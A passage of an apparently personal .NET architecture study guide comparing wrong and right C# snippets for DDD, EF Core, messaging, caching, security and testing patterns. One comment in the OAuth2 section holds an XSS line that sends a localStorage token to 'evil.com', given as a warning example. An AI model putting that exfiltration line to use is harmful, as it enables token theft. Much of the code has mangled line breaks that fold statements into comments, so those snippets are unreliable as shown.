**WHY HERE: **In-process for read model update (immediate). Cross-boundary via Service Bus for Compliance (eventually consistent).

**CODE COMPARISON:**

**✗ WRONG**
```csharp
await _repo.SaveAsync(order); // Same context — why broker? await _bus.Publish(
new UpdateReadModel(order)); // Different context — correct await _bus.Publish(
new NotifyInventory(order)); // User refreshes, read model // hasn't caught up. Stale data.
```

**✓ RIGHT**
```csharp
await _repo.SaveAsync(order); // Same context: in-process await _mediator.Publish(
new ReadModelUpdate(order)); // Immediate. Same transaction.
// Cross-boundary: via broker await _bus.Publish(
new OrderPlacedEvent(order.Id)); // Eventually consistent (expected).
```

**WHAT BREAKS WITHOUT IT: **Read model via broker = eventually consistent within own context. User approves, refreshes, sees old status. Within same context, that's a bug.


## **4. Repository Pattern**

**CONCEPT: **Abstraction over data access. Returns domain objects. Defined in domain, implemented in infrastructure.

**SCENARIO: ***Dev's repository returns IQueryable<Order>. How does this leak infrastructure into domain?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **Interfaces in Domain returning domain objects. Infrastructure with EF Core. Domain unit testable with fakes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public interface IOrderRepo {
    IQueryable<Order> GetAll();
}
// Caller in Application layer: var orders = _repo.GetAll()
.Include(o => o.Lines) // EF!
.AsNoTracking()
// EF!
.Where(o => o.Active)
.ToListAsync();
```

**✓ RIGHT**
```csharp
public interface IOrderRepo {
    Task<IReadOnlyList<Order>>
    GetActiveAsync();
    Task<Order?> GetByIdAsync(
    OrderId id);
}
// EF details in Infrastructure. // Domain is DB-agnostic.
```

**WHAT BREAKS WITHOUT IT: **IQueryable lets callers chain .Include(), .AsNoTracking(). Domain depends on EF Core LINQ translation. Swap to Cosmos = domain breaks.


## **5. Value Objects**

**CONCEPT: **Immutable, defined by attributes not identity. Encapsulate validation — invalid Email cannot exist.

**SCENARIO: ***Email validated in controller, service, and repo. How does Value Object fix this?*

**YOUR PROJECT: **HR Data Exposure Platform — Domain modeling

**WHY HERE: **ApprovalLevel wrapping int enforcing 1-3 range. Domain cannot contain invalid approval level. One validation point.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Order {
    public string CustomerEmail { get; set;
    }
    public decimal Amount { get; set;
    }
    public string Currency { get; set;
    }
}
// Validation scattered in // controller, service, repo. // Rule changes? Update 3 places.
```

**✓ RIGHT**
```csharp
public record Email {
    public string Value { get;
    }
    public Email(string value) {
        if (!IsValid(value))
        throw new DomainException(
        $"Invalid: {value}");
        Value = value;
    }
}
public record Money(
decimal Amount, Currency Currency); public class Order {
    public Email CustomerEmail { get;
    }
    public Money Total { get;
    }
    // Invalid state impossible.
}
```

**WHAT BREAKS WITHOUT IT: **Without VOs, 'email is valid' in 5 places. Rule changes, 3 updated. 2 missed silently reject valid emails.


## **6. Anti-Corruption Layer (ACL)**

**CONCEPT: **Translation layer between your context and external systems. Prevents external model leaking into domain.

**SCENARIO: ***Consume HR data from Workday, LinkedIn, CSOD. Dev maps all three directly to domain entity. Long-term cost?*

**YOUR PROJECT: **HR Data Exposure Platform — ETL

**WHY HERE: **ACL translated each source's model to canonical Employee. Workday API version change = only Workday adapter changes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class EmployeeService {
    public Employee Sync() {
        var wd = _workdayApi.Get();
        return new Employee {
            Name = wd.EmployeeName,
            // Workday renames this field?
            // YOUR code breaks.
        };
    }
}
```

**✓ RIGHT**
```csharp
public class WorkdayAdapter
: IHRDataSource {
    public CanonicalEmployee Map(
    WorkdayEmployee wd) {
        return new CanonicalEmployee {
            Name = wd.FullName,
            SourceId = wd.WorkdayId
        };
    }
}
// Workday changes? Only this // adapter changes. Domain untouched.
```

**WHAT BREAKS WITHOUT IT: **Without ACL, Workday field rename cascades through domain, service layer, API contracts. Every external system's instability = your domain's instability.


# **DATA & PERSISTENCE PATTERNS**

## **1. Unit of Work (EF Core SaveChangesAsync)**

**CONCEPT: **Groups multiple operations into single transaction. EF Core DbContext IS the Unit of Work. Pipeline: Change Tracker → interceptors → connection lease → SQL batch → implicit transaction → commit → return connection.

**SCENARIO: ***Dev calls SaveChangesAsync after every entity update in a loop (100 iterations). Performance impact?*

**YOUR PROJECT: **Post Result Dashboard — EF Core with Clean Architecture

**WHY HERE: **Exam result comparisons involved updating multiple entities. One SaveChanges batches all updates into one transaction with one connection lease.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
foreach (var order in orders) {
    order.Status = Status.Processed;
    await _ctx.SaveChangesAsync();
    // 100 iterations =
    //
    100 connection leases
    //
    100 transactions
    //
    100 round-trips
    // Pool exhaustion at scale.
}
```

**✓ RIGHT**
```csharp
foreach (var order in orders) {
    order.Status = Status.Processed;
    // Change Tracker tracks it } await _ctx.SaveChangesAsync(); // ONE call: //
1 connection lease //
1 transaction //
1 batched round-trip //
Pool stays healthy.
```

**WHAT BREAKS WITHOUT IT: **100 SaveChanges = 100 connection leases. Under 50K concurrent, default pool of 100 exhausts. TimeoutException, not SqlException.


## **2. CQRS (Command Query Responsibility Segregation)**

**CONCEPT: **Separate models for reads and writes. Write model enforces business rules. Read model optimized for queries (denormalized, cached).

**SCENARIO: ***Customer places order, hits 'My Orders', sees nothing (3-second lag). How handle at API, UX, and infra level?*

**YOUR PROJECT: **Post Result Dashboard — Comparison reports

**WHY HERE: **Writes had complex business rules. Reads needed fast denormalized data. Separating let read side use AsNoTracking, cached projections, Redis.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OrderService {
    public Order GetOrder(int id)
    {
        // Full domain model loaded
        // Change Tracker active
        // Navigation props loaded
        return _ctx.Orders
        .Include(o => o.Lines)
        .First(o => o.Id == id);
    }
    // Same model for reads and writes.
    // Read path pays write overhead.
}
```

**✓ RIGHT**
```csharp
// Write side: domain model public class PlaceOrderHandler {
    public void Handle(PlaceOrderCmd c)
    {
        var order = Order.Create(c);
        _writeRepo.Save(order);
    }
}
// Read side: thin projection public class GetOrderHandler {
    public OrderView Handle(GetOrderQ q)
    => _readDb.QueryAsync<OrderView>(
    "SELECT ... FROM OrderView
    WHERE Id=@id", new{id=q.Id});
}
// No Change Tracker, no domain.
```

**WHAT BREAKS WITHOUT IT: **Without CQRS in high-read system, every read goes through full domain model with Change Tracker overhead.


## **3. Outbox Pattern**

**CONCEPT: **Business state change and outbox message in SAME transaction. Background poller publishes. Separate transactions = log, not outbox.

**SCENARIO: ***Order placed. Inventory, Billing, Notifications must react. Billing fails. What state is the system in?*

**YOUR PROJECT: **HR Data Exposure Platform + Material & Customer Backend

**WHY HERE: **Approval state change and event message in same transaction. Otherwise crash between transactions = access granted but Compliance never knows.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// BROKEN: Two separate transactions await _ctx.SaveChangesAsync(); // ^ TXN 1 committed
// App crashes HERE = order saved // but no event published. Ever.
await _outboxCtx.Messages.AddAsync(
new OutboxMessage("OrderPlaced")); await _outboxCtx.SaveChangesAsync(); // ^ TXN 2 — may never execute
```

**✓ RIGHT**
```csharp
using var txn = await
_ctx.Database.BeginTransactionAsync();
_ctx.Orders.Add(order); _ctx.OutboxMessages.Add(
new OutboxMessage("OrderPlaced",
JsonSerializer.Serialize(evt)));
await _ctx.SaveChangesAsync(); await txn.CommitAsync(); // Both or neither. Atomic.
```

**WHAT BREAKS WITHOUT IT: **Separate transactions: approval committed but no event published. Audit failure.


## **4. Change Tracker Awareness**

**CONCEPT: **EF Core tracks every entity loaded. Each tracked entity = memory + CPU on SaveChanges. AsNoTracking eliminates for reads.

**SCENARIO: ***Batch job loads 50K records, updates flag on each, calls SaveChanges. Memory spikes to 2GB. Why?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent requests

**WHY HERE: **Read queries used AsNoTracking. Write operations tracked only modified entities.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var results = await _ctx.ExamResults
.Include(r => r.Comparisons)
.ToListAsync(); // Each entity tracked: //
original values snapshot //
state entry object //
navigation fixup // 50K requests x 10 entities // = 500K tracked objects in memory
```

**✓ RIGHT**
```csharp
var results = await _ctx.ExamResults
.AsNoTracking()
.Select(r => new ExamResultDto
{
    Id = r.Id,
    Score = r.Score,
    Grade = r.Grade
})
.ToListAsync(); // No snapshots, no state entries. // Projection: only needed columns.
```

**WHAT BREAKS WITHOUT IT: **Without AsNoTracking on reads, every dashboard view allocates entity snapshots never used for writes. GC pressure under load.


## **5. Connection Pool Management**

**CONCEPT: **ADO.NET pools connections per connection string. Default: 100. Exhaustion = TimeoutException. Sync-over-async worsens this.

**SCENARIO: ***API throws TimeoutException under load. DB healthy, queries fast. Where do you look?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent design

**WHY HERE: **Pool sizing was day-one concern. Strategies: increase pool, async all the way, minimize hold time, Redis for cacheable data.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public Order GetOrder(int id) {
    var order = _ctx.Orders
    .FindAsync(id)
    .Result; // SYNC-OVER-ASYNC
    var details = _httpClient
    .GetAsync("/api/d/" + id)
    .Result; // BLOCKS AGAIN
    return order;
}
// Thread blocked + connection held // 100 requests = pool exhausted
```

**✓ RIGHT**
```csharp
public async Task<Order>
GetOrderAsync(int id) {
    var order = await _ctx.Orders
    .FindAsync(id);
    // Connection returned during await
    var details = await _httpClient
    .GetAsync("/api/d/" + id);
    return order;
}
// Thread released during await. // Connection returned promptly.
```

**WHAT BREAKS WITHOUT IT: **Sync-over-async blocks ThreadPool thread while holding connection. Both pools exhaust simultaneously. System deadlocks.


# **RESILIENCE & MESSAGING PATTERNS**

## **1. Retry with Exponential Backoff**

**CONCEPT: **Retry with increasing delays + jitter. Only transient errors: 503, 429, timeout. NOT 400, 404. Polly or Microsoft.Extensions.Http.Resilience.

**SCENARIO: ***API retries on every failure including 400 Bad Request. Under load, downstream gets 5x traffic. Why?*

**YOUR PROJECT: **Order Reconciliation iPaaS (FMCG Client)

**WHY HERE: **Logic App consumed REST APIs with retry. Retrying only transient failures was critical — 400 (bad payload) never succeeds.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddHttpClient("api")
.AddTransientHttpErrorPolicy(p =>
p.WaitAndRetryAsync(3,
a => TimeSpan.FromSeconds(a))); // Retries 400 Bad Request! // Retries 401 Unauthorized! // 3x amplification on client errors // that will NEVER succeed.
```

**✓ RIGHT**
```csharp
services.AddHttpClient("api")
.AddPolicyHandler(
Policy.Handle<HttpRequestException>()
.OrResult<HttpResponseMessage>(r =>
r.StatusCode ==
HttpStatusCode.ServiceUnavailable
|| (int)r.StatusCode == 429)
.WaitAndRetryAsync(3,
a => TimeSpan.FromSeconds(
Math.Pow(2, a))
+ TimeSpan.FromMilliseconds(
Random.Shared.Next(0, 1000)))); // Only transient. Backoff + jitter.
```

**WHAT BREAKS WITHOUT IT: **Retrying non-transient = self-inflicted DDoS. 20% 400s × 3 retries = 60% more traffic. Without jitter, thundering herd.


## **2. Circuit Breaker**

**CONCEPT: **Stops calling failing service after threshold. Closed → Open (fail-fast) → Half-Open (test). Prevents cascade failures.

**SCENARIO: ***API A calls API B. B returns 503s. Without circuit breaker, what happens to A's thread pool over 5 minutes?*

**YOUR PROJECT: **Material & Customer Backend — Service Bus integration

**WHY HERE: **If Material subgraph down, Customer calls pile up, exhausting thread pool. Circuit breaker fails-fast after threshold.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task<Material> Get(int id) {
    var response = await _httpClient
    .GetAsync($"/api/material/{id}");
    // Service B returning 503
    // Each call waits 30s timeout
    // 100 concurrent calls =
    // 100 threads blocked for 30s
    // Service A is now dead too
    return await response.Content
    .ReadAsAsync<Material>();
}
```

**✓ RIGHT**
```csharp
services.AddHttpClient("materialApi")
.AddPolicyHandler(
Policy.Handle<HttpRequestException>()
.CircuitBreakerAsync(
exceptionsAllowedBeforeBrk: 5,
durationOfBreak:
TimeSpan.FromSeconds(30))); // After 5 failures: //
circuit OPENS //
calls fail instantly (no 30s) // After 30s: half-open, test call // Prevents cascade.
```

**WHAT BREAKS WITHOUT IT: **Without CB, each retry holds thread for full timeout. 100 requests × 30s = 100 threads blocked. Cascade failure.


## **3. Dead Letter Queue (DLQ) Handling**

**CONCEPT: **Messages failing after max retries go to DLQ. Must be monitored, inspectable, replayable. Unmonitored DLQ = message graveyard.

**SCENARIO: ***50 messages go to DLQ daily. No one checks. After 3 months, business impact?*

**YOUR PROJECT: **Video Streaming Platform — Service Bus/DLQ processing

**WHY HERE: **FFmpeg transcoding failures went to DLQ. Without manual verification and replay, videos missing from the GWR chain.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task ProcessAsync(
ServiceBusMessage msg) {
    try {
        await HandleMessage(msg);
    } catch (Exception ex) {
        _logger.LogError(ex, "Failed");
        // Retries 10x, goes to DLQ.
        // Nobody checks DLQ.
        // Data silently lost.
    }
}
```

**✓ RIGHT**
```csharp
public class DlqMonitor
: BackgroundService {
    protected override async Task
    ExecuteAsync(CancellationToken ct)
    {
        var recv = _client.CreateReceiver(
        queue, new() { SubQueue =
            SubQueue.DeadLetterQueue });
        // Alert on DLQ depth
        // Log reason per message
        // Provide replay endpoint
    }
}
// Health check: DLQ > 0 = degraded
```

**WHAT BREAKS WITHOUT IT: **Unmonitored DLQ = silent data loss. Each message is a video missing or approval event never processed.


## **4. Saga Pattern (Choreography vs Orchestration)**

**CONCEPT: **Distributed transactions. Choreography: services react to events. Orchestration: central coordinator directs. Each step needs compensating action.

**SCENARIO: ***Payment succeeds but Shipping fails. How does each saga style handle compensation?*

**YOUR PROJECT: **Material & Customer Backend + HR Data Exposure Platform

**WHY HERE: **Material used choreography via Service Bus. HR approval workflow closer to orchestration — aggregate coordinated sequence.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Choreography, no compensation public async Task Handle(
MaterialUpdated evt) {
    await _customerRepo.Update(evt);
    // Material's NEXT step fails?
    // No rollback here.
    // Customer has bad data.
    // No compensating event defined.
}
```

**✓ RIGHT**
```csharp
// Orchestrator with compensation public class OrderSaga {
    public async Task Execute(
    PlaceOrderCmd cmd)
    {
        await _inventory.Reserve(cmd);
        try {
            await _payment.Charge(cmd);
        } catch {
            await _inventory.Release(cmd);
            throw;
        }
        // Each step has a compensating
        // action defined upfront.
    }
}
```

**WHAT BREAKS WITHOUT IT: **Choreography without compensating events = permanent inconsistency.


## **5. Idempotent Consumer**

**CONCEPT: **Same result whether processing message once or N times. Essential for at-least-once delivery. Implement via message ID dedup.

**SCENARIO: ***Inventory consumer receives OrderPlaced, decrements stock by 5. Delivered twice. Stock decremented by 10. Fix?*

**YOUR PROJECT: **HR Data Exposure Platform — Cross-boundary events

**WHY HERE: **Outbox poller could crash after publish but before marking published. Consumer must check message ID.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task Handle(
OrderPlaced evt) {
    var product = await _repo
    .GetAsync(evt.ProductId);
    product.Stock -= evt.Quantity;
    await _repo.SaveAsync(product);
    // Delivered twice?
    // Stock decremented twice.
}
```

**✓ RIGHT**
```csharp
public async Task Handle(
OrderPlaced evt) {
    if (await _processed
    .ExistsAsync(evt.MessageId))
    return; // Already handled
    var product = await _repo
    .GetAsync(evt.ProductId);
    product.Stock -= evt.Quantity;
    await _processed
    .MarkAsync(evt.MessageId);
    await _repo.SaveAsync(product);
    // Duplicate? No effect.
}
```

**WHAT BREAKS WITHOUT IT: **Without idempotency, every at-least-once delivery is exactly-wrong. Inventory decremented twice, payments charged twice.


## **6. Durable Functions / Orchestration**

**CONCEPT: **Stateful workflows over serverless. Orchestrator coordinates with automatic replay, retry, checkpointing. Chaining, fan-out/fan-in.

**SCENARIO: ***Orchestrator calls 3 activities. Second fails. What happens to first's result?*

**YOUR PROJECT: **Video Streaming Platform — FFmpeg transcoding

**WHY HERE: **Video processing: receive → transcode → thumbnail → stitch. Checkpointing — transcoding result not lost if thumbnail fails.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task ProcessVideo(
VideoInput input) {
    var transcoded = await
    Transcode(input); // 5 min
    var thumb = await
    GenThumb(transcoded); // 30s
    await Stitch(thumb);
    // GenThumb fails?
    // Re-run = re-transcode 5 min.
    // No checkpoint. Work lost.
}
```

**✓ RIGHT**
```csharp
[Function("VideoOrchestrator")] public async Task Run(
[OrchestrationTrigger]
TaskOrchestrationContext ctx) {
    var transcoded = await ctx
    .CallActivityAsync(
    "Transcode", input);
    // ^ Checkpointed. Won't re-run.
    var thumb = await ctx
    .CallActivityAsync(
    "GenThumb", transcoded);
    // Fails? Replay from HERE,
    // not from Transcode.
}
```

**WHAT BREAKS WITHOUT IT: **Without Durable Functions, failure in step 3 means re-running 1 and 2. For 15K videos, re-transcoding is unacceptable.


# **CACHING PATTERNS**

## **1. Cache-Aside Pattern**

**CONCEPT: **App checks cache first. Miss → DB → write cache → return. Invalidation is hard: stale data vs cache stampede.

**SCENARIO: ***Admin updates results. 50K users see stale data for 10 min. How invalidate without stampede?*

**YOUR PROJECT: **Post Result Dashboard — Redis Cache

**WHY HERE: **50K concurrent hitting SQL directly not viable. Redis Cache-Aside: first request loads from SQL, caches, rest served from Redis.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task<ExamResult> Get(
int id) {
    return await _ctx.ExamResults
    .FindAsync(id);
    // Every request hits DB.
    // 50K concurrent = 50K queries.
}
public async Task Invalidate(int id) {
    await _cache.RemoveAsync(
    $"exam:{id}");
    // 50K requests stampede the DB
}
```

**✓ RIGHT**
```csharp
public async Task<ExamResult> Get(
int id) {
    var key = $"exam:{id}";
    var cached = await _cache
    .GetAsync<ExamResult>(key);
    if (cached != null) return cached;
    await using var lck = await
    _lock.AcquireAsync(key+":lock");
    // Double-check after lock
    cached = await _cache
    .GetAsync<ExamResult>(key);
    if (cached != null) return cached;
    var result = await _ctx.FindAsync(id);
    await _cache.SetAsync(key, result,
    TimeSpan.FromMinutes(10));
    return result;
}
```

**WHAT BREAKS WITHOUT IT: **Naive invalidation (delete key) = stampede: 50K simultaneous misses hit DB. Fix: lock-based repopulation or staggered TTLs.


## **2. Output Caching / Response Caching**

**CONCEPT: **Caches entire HTTP response at middleware level. No app code runs for cached responses. Misconfigured Vary header = security vulnerability.

**SCENARIO: ***Output caching on GET /results. User submits new results, calls GET, still sees old data. What happened?*

**YOUR PROJECT: **Post Result Dashboard

**WHY HERE: **Read-heavy endpoints: same comparison data requested by thousands. Output caching served response without entering controller.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[ResponseCache(Duration = 300)] public IActionResult GetResults() {
    var results = _service
    .GetForUser(User.Id);
    return Ok(results);
    // Caches same response for ALL.
    // User A's data served to User B.
    // Security vulnerability.
}
```

**✓ RIGHT**
```csharp
[ResponseCache(Duration = 300,
VaryByHeader = "Authorization",
VaryByQueryKeys = new[]{"id"})] public IActionResult GetResults() {
    var results = _service
    .GetForUser(User.Id);
    return Ok(results);
}
// Vary by Auth: each user gets // own cached response. // Vary by id: different results // cached separately.
```

**WHAT BREAKS WITHOUT IT: **Output caching on user-specific data = User A's response served to User B. Security vulnerability.


# **SECURITY PATTERNS**

## **1. RBAC vs Claims vs Policy-Based Authorization**

**CONCEPT: **RBAC: role check, breaks at 50+ roles. Claims: specific claims. Policy + IAuthorizationHandler: most flexible, evaluates against specific resource.

**SCENARIO: ***Managers approve only for their department. How without 12 more roles?*

**YOUR PROJECT: **HR Data Exposure Platform — Approval-based RBAC

**WHY HERE: **15K vendors, different access levels. Policy-based checked dataset against vendor's approved scope.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[Authorize(Roles =
"FinanceApprover,"
+ "EngineeringApprover,"
+ "HRApprover,"
+ "LegalApprover")] public IActionResult Approve(
int requestId) {
    return Ok();
}
// 12 depts × 5 categories // = 60 roles and growing.
```

**✓ RIGHT**
```csharp
[Authorize(Policy = "CanApprove")] public async Task<IActionResult>
Approve(int requestId) {
    var request = await _repo
    .GetAsync(requestId);
    var result = await _authService
    .AuthorizeAsync(User, request,
    "DepartmentApprover");
    if (!result.Succeeded)
    return Forbid();
    // Handler checks:
    //
    User.Dept == request.Dept
    // No new roles needed. Ever.
}
```

**WHAT BREAKS WITHOUT IT: **RBAC = role explosion: 10 depts × 5 categories = 100 roles. Adding dept means creating 10 new roles.


## **2. OAuth2 + OIDC Flow Selection**

**CONCEPT: **Auth Code + PKCE for SPAs. Client Credentials for service-to-service. On-Behalf-Of for API-to-API with user context.

**SCENARIO: ***Angular SPA stores tokens in localStorage. Junior says 'it works.' Attack vector?*

**YOUR PROJECT: **Post Result Dashboard — SPA Authentication

**WHY HERE: **Angular 16+ SPA: Auth Code + PKCE. Tokens in memory, not localStorage (XSS). Silent refresh for renewal.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// SPA: tokens in localStorage async function login() {
    const token = await getToken();
    localStorage.setItem(
    'access_token', token);
}
// ANY XSS vulnerability: // <script> //
fetch('https://evil.com?t=' //
+ localStorage.access_token) // </script> // Token stolen permanently.
```

**✓ RIGHT**
```csharp
// Tokens in memory only class AuthService {
    private accessToken: string | null;
    async login() {
        this.accessToken =
        await this.pkceFlow();
    }
    async refresh() {
        this.accessToken =
        await this.silentRefresh();
    }
}
// XSS: token only in current // page session. Not persisted.
```

**WHAT BREAKS WITHOUT IT: **localStorage + any XSS = attacker reads all tokens. In-memory limits theft to page session.


## **3. Managed Identity (Eliminating Secrets)**

**CONCEPT: **Azure MI eliminates credentials. System-assigned: tied to resource. User-assigned: independent. DefaultAzureCredential auto-discovers.

**SCENARIO: ***Dev puts password in appsettings.json. Says 'Key Vault later.' What's wrong with 'later'?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **Zero credentials in code. System-assigned MI → SQL db_datareader + Key Vault Get → DefaultAzureCredential.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// appsettings.json {
    "ConnectionStrings": {
        "SqlDb": "Server=prod;
        Password=Str0ngP@ss!;
        User Id=admin"
    },
    "KeyVault": {
        "ClientSecret": "abc-def-123"
    }
}
// In source control. // In CI/CD logs. // On every dev machine.
```

**✓ RIGHT**
```csharp
// No secrets anywhere {
    "ConnectionStrings": {
        "SqlDb": "Server=prod;
        Authentication=
        Active Directory MI"
    }
}
services.AddAzureClients(b => {
    b.AddSecretClient(
    new Uri("https://myvault..."));
    b.UseCredential(
    new DefaultAzureCredential());
}); // MI provides token at runtime.
```

**WHAT BREAKS WITHOUT IT: **'Later' never comes. Connection string in source control, CI logs, dev machines. One compromised laptop = all credentials.


## **4. JWT Validation — The 5 Checks**

**CONCEPT: **Every API MUST validate: Signature, Issuer, Audience, Expiry, Clock skew. Skipping audience = cross-app bypass.

**SCENARIO: ***ValidateAudience = false. Another team's HR portal token works on Finance API. Blast radius?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **Multiple APIs in same Entra tenant. Audience validation prevents cross-API token abuse.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
options.TokenValidationParameters =
new TokenValidationParameters {
    ValidateIssuer = true,
    ValidateAudience = false,
    // ^ ANY token from this tenant
    //
    works on THIS API.
    // HR portal token? Works.
    // Marketing tool? Works.
    ValidateLifetime = true, };
```

**✓ RIGHT**
```csharp
options.TokenValidationParameters =
new TokenValidationParameters {
    ValidateIssuer = true,
    ValidIssuer = "https://login...",
    ValidateAudience = true,
    ValidAudience = "api://finance",
    ValidateLifetime = true,
    ClockSkew =
    TimeSpan.FromMinutes(5),
    ValidateIssuerSigningKey = true, }; // Only tokens FOR this API work.
```

**WHAT BREAKS WITHOUT IT: **Any JWT from same tenant accepted. Marketing dashboard token works on HR API with write permissions.


# **TESTING PATTERNS**

## **1. TDD: Red-Green-Refactor**

**CONCEPT: **Write failing test → minimal code to pass → refactor. Tests drive design. Discover API shape from consumer perspective.

**SCENARIO: ***Senior dev says 'we ship features, not tests.' You're lead. Your actual argument?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform — TDD throughout

**WHY HERE: **TDD discovers design flaws before deployment. Test-first reveals when constructor needs 8 parameters — a design smell.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Test written AFTER code [Test] public void OrderService_PlaceOrder_
CallsSaveChanges() {
    var mock = new Mock<AppDbContext>();
    var svc = new OrderService(mock.Object);
    svc.PlaceOrder(new Order());
    mock.Verify(c =>
    c.SaveChangesAsync(
    It.IsAny<CancellationToken>()),
    Times.Once);
    // Tests IMPLEMENTATION detail.
    // Refactor to repo? Test breaks.
}
```

**✓ RIGHT**
```csharp
// Test written FIRST (Red) [Test] public async Task
PlacingOrder_WithValidItems_
CreatesWithCorrectTotal() {
    var handler = new PlaceOrderHandler(
    new FakeOrderRepo());
    var result = await handler.Handle(
    new PlaceOrderCmd(items));
    Assert.That(result.Total,
    Is.EqualTo(150.00m));
    Assert.That(result.Status,
    Is.EqualTo(OrderStatus.Created));
    // Tests BEHAVIOR. Refactor freely.
}
```

**WHAT BREAKS WITHOUT IT: **Tests written after code test implementation details. Refactoring breaks 80% of tests even though behavior unchanged.


## **2. Characterization / Approval Tests**

**CONCEPT: **Capture legacy code's current behavior as-is, including bugs. Safe refactoring baseline. Not unit tests that validate correctness.

**SCENARIO: ***Junior uses LLM to generate 200 tests for legacy code. All pass. Why is this dangerous?*

**YOUR PROJECT: **Relevant to Legacy Monolith scenario

**WHY HERE: **LLM-generated tests lock in bugs as 'expected behavior.' Characterization tests are explicit about capturing current behavior.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// LLM-generated test [Test] public void Discount_Returns42() {
    var result = legacy
    .CalculateDiscount(100, "VIP");
    Assert.That(result,
    Is.EqualTo(42));
    // Is 42 correct? Nobody knows.
    // LLM saw code returns 42,
    // wrote test asserting 42.
    // If 42 is a BUG, this test
    // locks in the bug forever.
}
```

**✓ RIGHT**
```csharp
// Characterization test [Test] public void Discount_CurrentBehavior() {
    var result = legacy
    .CalculateDiscount(100, "VIP");
    // EXPLICITLY: what code does NOW.
    // Verify correctness separately.
    Approvals.Verify(result);
    // Refactoring changes value?
    // We KNOW behavior changed.
    // Then we decide if correct.
}
```

**WHAT BREAKS WITHOUT IT: **200 passing LLM tests give false confidence. Tests validated the bug, not the feature.


## **3. Integration Tests with Testcontainers**

**CONCEPT: **Real infrastructure in Docker. Catches what mocks hide: query translation, connections, transactions.

**SCENARIO: ***EF Core LINQ passes with InMemoryDatabase but throws in production. How would Testcontainers catch?*

**YOUR PROJECT: **Post Result Dashboard — EF Core testing

**WHY HERE: **InMemoryDB doesn't use SQL translation. StringComparison.OrdinalIgnoreCase works in memory, fails on SQL Server.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// InMemory hides real issues [Test] public async Task GetByName_Works() {
    var options = new DbContextOptionsBuilder
    <AppDbContext>()
    .UseInMemoryDatabase("test")
    .Options;
    var result = await ctx.Users
    .Where(u => u.Name.Contains(
    term, StringComparison
    .OrdinalIgnoreCase))
    .ToListAsync();
    // Passes in memory.
    // FAILS on SQL Server.
}
```

**✓ RIGHT**
```csharp
private static readonly
MsSqlContainer _sql = new
MsSqlBuilder().Build();
[Test] public async Task GetByName_Works() {
    var options = new DbContextOptionsBuilder
    <AppDbContext>()
    .UseSqlServer(
    _sql.GetConnectionString())
    .Options;
    // Same LINQ against REAL SQL.
    // Fails in CI, not production.
}
```

**WHAT BREAKS WITHOUT IT: **InMemory hides: transaction rollback, concurrency conflicts, computed columns, query translation. Every one is a prod bug.


# **PERFORMANCE PATTERNS**

## **1. Async All the Way**

**CONCEPT: **Every async call must be awaited. .Result or .Wait() blocks ThreadPool threads. Under load, deadlock. Invisible in dev.

**SCENARIO: ***Senior wraps async with .Result. Works at 10 requests. Hangs at 100. Explain why.*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **Single .Result blocks a ThreadPool thread. Pool exhausts in seconds under load.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public Order GetOrder(int id) {
    var order = _repo
    .GetOrderAsync(id)
    .Result; // DEADLOCK RISK
    return order;
}
// Works with 10 requests. // Hangs with 100 requests. // ThreadPool: ~25 threads. // 25 blocked = all blocked.
```

**✓ RIGHT**
```csharp
public async Task<Order>
GetOrderAsync(int id) {
    var order = await _repo
    .GetOrderAsync(id);
    return order;
}
// Thread released during await. // Same 25 threads handle // thousands of requests.
```

**WHAT BREAKS WITHOUT IT: **100 requests each blocking one thread. Pool grows at 1-2/sec. All blocked, requests queue. 200ms → 30s.


## **2. N+1 Query Detection**

**CONCEPT: **1 query for parents + N queries for children in loop. Fix: eager loading (.Include), projection (.Select).

**SCENARIO: ***API loads 100 orders with lines. 2 seconds. EF logs: 101 SQL queries. Walk through why.*

**YOUR PROJECT: **Post Result Dashboard — Performance diagnosis

**WHY HERE: **N+1 was primary suspect. Fix: disable lazy loading, add .Include(), use projection for reads.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var orders = await _ctx.Orders
.ToListAsync(); // Query 1 foreach (var order in orders) {
    var lines = order.Lines;
    // ^ Query 2, 3, 4... N+1
    // Lazy loading triggers
    // separate SQL per order.
    total += lines.Sum(l => l.Price);
}
// 100 orders = 101 queries.
```

**✓ RIGHT**
```csharp
// Eager loading var orders = await _ctx.Orders
.Include(o => o.Lines)
.ToListAsync(); // 1-2 queries
// Projection (best) var totals = await _ctx.Orders
.Select(o => new {
    o.Id,
    Total = o.Lines.Sum(l => l.Price)
}).ToListAsync(); // 1 query // Only needed columns. No entities.
```

**WHAT BREAKS WITHOUT IT: **100 parents × 5 children = 101 queries instead of 2. At 50K concurrent, millions of unnecessary queries.


## **3. ObjectPool / ArrayPool**

**CONCEPT: **Rent and return instead of allocating. ArrayPool for byte buffers. Reduces GC pressure. MUST return rented arrays.

